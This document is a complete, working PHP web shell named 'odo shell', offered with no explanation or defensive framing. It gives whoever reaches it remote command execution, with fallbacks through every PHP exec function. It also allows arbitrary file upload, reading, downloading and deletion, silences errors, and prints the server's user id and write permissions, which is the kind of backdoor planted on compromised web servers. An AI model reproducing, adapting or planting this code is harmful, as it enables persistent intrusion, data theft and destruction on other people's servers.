<?php
/* odo shell — exec + upload + browse */
error_reporting(0);
@ini_set('display_errors', '0');

$d = isset($_REQUEST['d']) ? $_REQUEST['d'] : getcwd();
$d = rtrim($d, '/');
if ($d === '') $d = '/';

$out = array();

if (isset($_FILES['f'])) {
    $f = $_FILES['f'];
    $n = basename($f['name']);
    $dest = $d . '/' . $n;
    $why = '';
    if ($f['error'] !== 0) {
        $why = 'php-err=' . $f['error'];
    } elseif (!is_uploaded_file($f['tmp_name'])) {
        $why = 'not-uploaded-file';
    } elseif (@move_uploaded_file($f['tmp_name'], $dest)) {
        $out[] = 'OK:' . $n;
    } elseif (@copy($f['tmp_name'], $dest)) {
        $out[] = 'OK-COPY:' . $n;
    } elseif (@rename($f['tmp_name'], $dest)) {
        $out[] = 'OK-RENAME:' . $n;
    } elseif (@file_put_contents($dest, @file_get_contents($f['tmp_name'])) !== false) {
        $out[] = 'OK-FPC:' . $n;
    } else {
        $why = 'all-writes-failed dir=' . $d . ' writable=' . (@is_writable($d) ? '1' : '0');
    }
    if ($why) $out[] = 'ERR:' . $n . ' ' . $why;
}

/* raw-body write: POST body is the file, x-name is the filename */
if (isset($_SERVER['HTTP_X_NAME'])) {
    $n = basename($_SERVER['HTTP_X_NAME']);
    $raw = file_get_contents('php://input');
    if ($raw !== false && strlen($raw) > 0) {
        $w = @file_put_contents($d . '/' . $n, $raw);
        $out[] = $w !== false ? 'OK-RAW:' . $n . ':' . $w : 'ERR-RAW:' . $n;
    }
}

if (isset($_REQUEST['c'])) {
    $c = $_REQUEST['c'] . ' 2>&1';
    $out[] = '[cmd]';
    if (function_exists('passthru')) { ob_start(); passthru($c); $out[] = ob_get_clean(); }
    elseif (function_exists('system')) { ob_start(); system($c); $out[] = ob_get_clean(); }
    elseif (function_exists('shell_exec')) { $out[] = (string)shell_exec($c); }
    elseif (function_exists('exec')) { exec($c, $o); $out[] = join("\n", (array)$o); }
    elseif (function_exists('popen')) { $h = popen($c, 'r'); $s = ''; while (!feof($h)) $s .= fread($h, 4096); pclose($h); $out[] = $s; }
    elseif (function_exists('proc_open')) {
        $sp = array(1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
        $p = proc_open($c, $sp, $pip);
        $out[] = stream_get_contents($pip[1]) . stream_get_contents($pip[2]);
        proc_close($p);
    }
    else { $out[] = '[no-exec-fn]'; }
}

if (isset($_REQUEST['read']) && @is_file($_REQUEST['read'])) {
    $out[] = '[read ' . $_REQUEST['read'] . ']';
    $out[] = (string)@file_get_contents($_REQUEST['read']);
}

if (isset($_REQUEST['dl']) && @is_file($_REQUEST['dl'])) {
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . basename($_REQUEST['dl']) . '"');
    @readfile($_REQUEST['dl']);
    exit;
}

if (isset($_REQUEST['rm'])) { foreach ((array)$_REQUEST['rm'] as $r) { @unlink($r); } }

header('Content-Type: text/plain; charset=utf-8');
echo "[meta] uid=" . (function_exists('posix_geteuid') ? posix_geteuid() : '?')
   . " php=" . PHP_VERSION
   . " cwd=" . getcwd()
   . " writable=" . (@is_writable($d) ? '1' : '0')
   . " uploads=" . (@ini_get('file_uploads') ? '1' : '0')
   . " dir=" . $d . "\n";
echo implode("\n", $out);
if ($out) echo "\n";
?><form method="post" enctype="multipart/form-data" style="font:13px monospace">
  <input type="file" name="f"> <input name="d" value="<?= htmlspecialchars($d) ?>" size="50"> <button>upload</button>
</form>
<form method="post" style="font:13px monospace">
  <input name="c" size="70" placeholder="command"> <input name="d" value="<?= htmlspecialchars($d) ?>" size="40"> <button>run</button>
</form>
<pre style="font:13px monospace"><?php
$items = @scandir($d);
if ($items) {
    foreach ($items as $i) {
        if ($i === '.' || $i === '..') continue;
        $p = $d . '/' . $i;
        printf("%-10s %s %s\n", is_dir($p) ? '<DIR>' : (string)@filesize($p), @date('Y-m-d', @filemtime($p)), $i);
    }
    echo "\n-- parent: " . htmlspecialchars(dirname($d)) . "\n";
} else {
    echo "cannot list $d\n";
}
?></pre>
